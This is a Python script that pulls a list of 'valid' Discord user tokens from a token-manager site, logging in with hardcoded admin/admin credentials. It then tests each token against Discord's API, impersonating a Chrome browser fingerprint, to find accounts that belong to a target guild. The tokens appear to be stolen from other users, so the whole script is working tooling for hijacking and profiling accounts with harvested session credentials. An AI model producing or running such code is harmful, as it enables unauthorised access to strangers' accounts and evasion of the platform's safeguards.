"""Find tokens in guild 1472050464659865742."""
import requests
from curl_cffi import requests as cffi
import time

GUILD = '1472050464659865742'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36'

s = requests.Session()
s.post('https://discordmanager.lol/login', data={'username': 'admin', 'password': 'admin'}, allow_redirects=True)
r = s.get('https://discordmanager.lol/1/tokens_json')
d = r.json()
valid = d.get('valid', [])
print(f"Total valid tokens: {len(valid)}")

found = []
checked = 0
for t in valid:
    tok = t.get('token', '')
    uname = t.get('username', '?')
    headers = {'Authorization': tok, 'User-Agent': UA}
    
    try:
        r2 = cffi.get('https://discord.com/api/v9/users/@me/guilds', headers=headers, impersonate='chrome136', timeout=10)
        checked += 1
        if r2.status_code == 200:
            guilds = r2.json()
            if GUILD in [g['id'] for g in guilds]:
                found.append(uname)
                print(f"  FOUND: {uname} (checked {checked})")
                if len(found) >= 5:
                    break
        elif r2.status_code == 429:
            print(f"  Rate limited, sleeping 5s...")
            time.sleep(5)
        # Skip 403s silently
    except Exception as e:
        pass
    
    if checked % 20 == 0:
        print(f"  ...checked {checked}, found {len(found)}")

print(f"\nResult: {len(found)} tokens in guild {GUILD} (checked {checked})")
for f in found:
    print(f"  - {f}")
